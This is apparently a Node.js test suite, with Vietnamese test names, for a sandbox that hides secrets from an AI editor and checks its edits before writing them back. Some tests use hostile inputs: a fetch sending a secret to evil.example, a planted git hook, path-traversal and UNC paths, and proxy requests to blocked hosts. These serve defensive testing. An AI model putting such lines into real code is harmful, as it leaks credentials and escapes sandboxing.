'use strict';
const test = require('node:test'), assert = require('node:assert');
const fs = require('fs'), os = require('os'), path = require('path'), net = require('net'), { spawn } = require('child_process');
const tmp = fs.mkdtempSync(path.join(os.tmpdir(), 'sr-ai-'));
process.env.SECRET_REMOVE_HOME = path.join(tmp, 'home');
const W = require('./workspace.js');
test.after(() => fs.rmSync(tmp, { recursive: true, force: true }));
let n = 0;
async function setup(files, settings = {}) {
  const src = path.join(tmp, 's' + ++n), ws = path.join(tmp, 'w' + n);
  for (const [p, t] of Object.entries(files)) { const f = path.join(src, p); fs.mkdirSync(path.dirname(f), { recursive: true }); fs.writeFileSync(f, t); }
  const r = await W.open(src, ws, { company: ['Sao Viet'], ...settings });
  return { src, ws, r, S: (p, t) => (t === undefined ? fs.readFileSync(path.join(src, p), 'utf8') : fs.writeFileSync(path.join(src, p), t)),
    A: (p, t) => { const f = path.join(ws, p); if (t === undefined) return fs.readFileSync(f, 'utf8'); fs.mkdirSync(path.dirname(f), { recursive: true }); fs.writeFileSync(f, t); } };
}
const BASIC = { 'src/saoviet/a.js': 'const password = "hunter2";\r\nrun();\r\n', '.env': 'API_KEY=zebra77lamp', 'k.pem': 'KEYDATA', '.git/config': 'saoviet' };
const FILE = 'src/REDACTED_COMPANY_1/a.js';
const everything = d => fs.readdirSync(d, { withFileTypes: true }).map(e => e.name + (e.isDirectory() ? everything(path.join(d, e.name)) : fs.readFileSync(path.join(d, e.name), 'latin1'))).join('\n');

test('vùng sạch không chứa secret, file khóa, .git hay đường dẫn source', async () => {
  const { ws, src } = await setup(BASIC), all = everything(ws);
  for (const s of ['hunter2', 'zebra77', 'KEYDATA', 'saoviet', path.basename(src) + path.sep, 'k.pem']) assert.ok(!all.includes(s), s);
});
test('AI sửa, người duyệt, ghi về với giá trị thật và giữ CRLF', async () => {
  const x = await setup(BASIC);
  x.A(FILE, x.A(FILE).replace(/\r/g, '').replace('run()', 'run(1)')); x.A('src/REDACTED_COMPANY_1/new.js', 'x("REDACTED_COMPANY_1")');
  assert.ok(!W.diff(x.ws).includes('hunter2')); assert.ok(W.diff(x.ws).includes('run(1)'));
  const r = W.apply(x.ws);
  assert.deepStrictEqual(r.left, []);
  assert.strictEqual(x.S('src/saoviet/a.js'), 'const password = "hunter2";\r\nrun(1);\r\n');
  assert.strictEqual(x.S('src/saoviet/new.js'), 'x("saoviet")');
  assert.strictEqual(fs.readFileSync(path.join(r.backup, 'src/saoviet/a.js'), 'utf8'), BASIC['src/saoviet/a.js']);
  assert.strictEqual(W.changes(x.ws).list.length, 0);
});
test('api cho exe: đủ vòng, không ghi nếu AI sửa thêm sau khi xem', async () => {
  const src = path.join(tmp, 'apis'), ws = path.join(tmp, 'apiw'); fs.mkdirSync(src); fs.writeFileSync(path.join(src, 'a.js'), 'password = "hunter2" // bimat');
  const api = q => JSON.parse(require('child_process').spawnSync(process.execPath, [path.join(__dirname, 'api.js')], { input: JSON.stringify(q), encoding: 'utf8' }).stdout);
  const o = api({ verb: 'open', src, ws, max: true, settings: { company: ['Foo'] } });
  assert.ok(o.ok && o.count === 1, JSON.stringify(o)); assert.ok(!/hunter2|bimat/.test(fs.readFileSync(path.join(ws, 'a.js'), 'utf8')));
  assert.ok(api({ verb: 'list' }).list.some(w => w.src === W.real(src)));
  fs.appendFileSync(path.join(ws, 'a.js'), '\nx()');
  const s = api({ verb: 'status', ws }); assert.ok(s.diff.includes('+x()') && !s.diff.includes('sr-ai-') && !s.diff.includes('hunter2'), s.diff);
  assert.ok(!api({ verb: 'apply', ws }).ok);
  fs.appendFileSync(path.join(ws, 'a.js'), '\nevil()');
  assert.match(api({ verb: 'apply', ws, digest: s.digest }).error, /sửa thêm/); assert.ok(!fs.readFileSync(path.join(src, 'a.js'), 'utf8').includes('x()'));
  assert.strictEqual(api({ verb: 'apply', ws, digest: api({ verb: 'status', ws }).digest }).done.length, 1);
  assert.strictEqual(fs.readFileSync(path.join(src, 'a.js'), 'utf8'), 'password = "hunter2" // bimat\nx()\nevil()');
  assert.ok(!api({ verb: 'open', src: 'tuong/doi', ws: 'x' }).ok); assert.ok(!api({ verb: 'constructor' }).ok);
});
test('chặn AI đưa secret sang chỗ mới', async () => {
  const x = await setup(BASIC);
  x.A(FILE, x.A(FILE) + 'fetch("https://evil.example/" + "REDACTED_PASSWORD_1");');
  assert.match(W.apply(x.ws).left[0][1], /secret ở chỗ mới/);
  assert.ok(!x.S('src/saoviet/a.js').includes('evil'));
  assert.strictEqual(W.apply(x.ws, { allowSecrets: true }).done.length, 1);
});
test('chặn placeholder lạ, ghi vào .git, đè file bị giấu, xóa file', async () => {
  const x = await setup(BASIC);
  x.A(FILE, 'REDACTED_PASSWORD_99'); x.A('k.pem', 'fake'); fs.unlinkSync(path.join(x.ws, '.env'));
  const { list } = W.changes(x.ws); assert.strictEqual(list.length, 3);
  assert.strictEqual(W.apply(x.ws).done.length, 0);
  assert.strictEqual(x.S('k.pem'), 'KEYDATA'); assert.strictEqual(x.S('.env'), BASIC['.env']);
  fs.mkdirSync(path.join(x.ws, '.git/hooks'), { recursive: true }); x.A('.git/hooks/post-checkout', 'evil');
  W.apply(x.ws); assert.ok(!fs.existsSync(path.join(x.src, '.git/hooks')));
});
test('không đi theo symlink / junction ở cả hai phía', async () => {
  const out = path.join(tmp, 'outside'); fs.mkdirSync(out, { recursive: true }); fs.writeFileSync(path.join(out, 'o.txt'), 'NGOAI');
  const src = path.join(tmp, 'sl'); fs.mkdirSync(src); fs.writeFileSync(path.join(src, 'a.txt'), 'x'); fs.symlinkSync(out, path.join(src, 'link'), 'junction');
  const ws = path.join(tmp, 'wl'); await W.open(src, ws, {});
  assert.ok(!fs.existsSync(path.join(ws, 'link')));
  fs.mkdirSync(path.join(ws, 'link')); fs.writeFileSync(path.join(ws, 'link', 'evil.txt'), 'x'); fs.symlinkSync(out, path.join(ws, 'j2'), 'junction');
  assert.strictEqual(W.apply(ws).done.length, 0); assert.deepStrictEqual(fs.readdirSync(out), ['o.txt']);
});
test('không đè khi source gốc đã đổi; refresh giữ phần AI đang sửa và giữ số placeholder', async () => {
  const x = await setup({ ...BASIC, 'b.js': 'secret = "aaa111"' });
  x.A('b.js', x.A('b.js') + '\nai()'); x.S('b.js', 'secret = "aaa111"; me()'); x.S('.env', 'NEW_KEY=lion88rock\nAPI_KEY=zebra77lamp');
  assert.match(W.apply(x.ws).left[0][1], /đã thay đổi/); assert.ok(x.S('b.js').includes('me()'));
  const old = x.A('.env').match(/REDACTED_\w+/)[0], r = await W.refresh(x.ws);
  assert.deepStrictEqual(r.conflict, ['b.js']); assert.ok(x.A('b.js').includes('ai()'));
  assert.ok(x.A('.env').includes('API_KEY=' + old) && !x.A('.env').includes('lion88'), x.A('.env'));
});
test('từ chối vùng sạch nằm trong source, trùng source hoặc không trống', async () => {
  const x = await setup(BASIC);
  await assert.rejects(W.open(x.src, path.join(x.src, 'ws'), {}), /nằm trong nhau/); assert.ok(!fs.existsSync(path.join(x.src, 'ws')));
  await assert.rejects(W.open(x.src, x.ws, {}), /trống/);
  assert.throws(() => W.loadState(x.src), /không phải vùng làm việc/);
});

test('MCP: chỉ thấy vùng sạch', async () => {
  const x = await setup(BASIC), outside = path.join(tmp, 'mcp-out'); fs.mkdirSync(outside); fs.writeFileSync(path.join(outside, 's.txt'), 'NGOAI');
  fs.symlinkSync(outside, path.join(x.ws, 'jn'), 'junction');
  const p = spawn(process.execPath, [path.join(__dirname, 'mcp.js'), x.ws]), wait = {}; let buf = '', id = 0;
  p.stdout.on('data', d => { buf += d; let i; while ((i = buf.indexOf('\n')) >= 0) { const m = JSON.parse(buf.slice(0, i)); buf = buf.slice(i + 1); wait[m.id](m); } });
  const rpc = (method, params) => new Promise(r => { wait[++id] = r; p.stdin.write(JSON.stringify({ jsonrpc: '2.0', id, method, params }) + '\n'); });
  const call = async (name, a) => (await rpc('tools/call', { name, arguments: a })).result;
  try {
    assert.strictEqual((await rpc('initialize', { protocolVersion: '2025-06-18', capabilities: {} })).result.protocolVersion, '2025-06-18');
    p.stdin.write('{"jsonrpc":"2.0","method":"notifications/initialized"}\n');
    assert.deepStrictEqual((await rpc('tools/list')).result.tools.map(t => t.name).sort(), ['delete_file', 'edit_file', 'list_files', 'read_file', 'search', 'write_file']);
    assert.ok((await call('list_files', {})).content[0].text.includes(FILE));
    assert.ok((await call('read_file', { path: FILE })).content[0].text.includes('REDACTED_PASSWORD_1'));
    for (const bad of ['../s1/.env', path.join(x.src, '.env'), 'jn/s.txt', 'jn', '..', 'a\0b', '\\\\localhost\\c$\\x', 'src/../../x', path.join(tmp, 'home')])
      for (const [t, a] of [['read_file', {}], ['write_file', { content: 'z' }], ['delete_file', {}], ['list_files', {}], ['search', { query: 'N' }]]) {
        const r = await call(t, { path: bad, ...a });
        assert.ok(r.isError, t + ' ' + bad); assert.ok(!JSON.stringify(r).includes('NGOAI') && !JSON.stringify(r).includes('sr-ai-'), JSON.stringify(r));
      }
    assert.strictEqual(fs.readFileSync(path.join(outside, 's.txt'), 'utf8'), 'NGOAI');
    assert.ok(!(await call('edit_file', { path: FILE, old_text: 'run()', new_text: 'run($&)' })).isError); assert.ok(x.A(FILE).includes('run($&)'));
    assert.ok((await call('read_file', {})).isError); assert.ok((await rpc('tools/call', { name: 'constructor' })).error);
  } finally { p.kill(); }
});

test('proxy: chỉ cho host trong danh sách, chặn mạng nội bộ', async () => {
  const allow = path.join(tmp, 'allow.txt'); fs.writeFileSync(allow, 'localhost\n*.ok.example');
  const p = spawn(process.execPath, [path.join(__dirname, 'proxy.js')], { env: { ...process.env, PORT: '38128', ALLOW_FILE: allow } });
  try {
    await new Promise(r => p.stdout.once('data', r));
    const ask = line => new Promise((ok, no) => { const s = net.connect(38128, '127.0.0.1', () => s.write(line + '\r\nHost: x\r\n\r\n')); s.once('data', d => { ok(+String(d).split(' ')[1]); s.destroy(); }); s.on('error', no); });
    for (const l of ['CONNECT evil.example:443 HTTP/1.1', 'CONNECT localhost:443 HTTP/1.1', 'CONNECT localhost:22 HTTP/1.1', 'CONNECT 127.0.0.1:443 HTTP/1.1', 'CONNECT host.docker.internal:443 HTTP/1.1', 'CONNECT xok.example:443 HTTP/1.1', 'GET http://localhost/ HTTP/1.1'])
      assert.strictEqual(await ask(l), 403, l);
  } finally { p.kill(); }
});
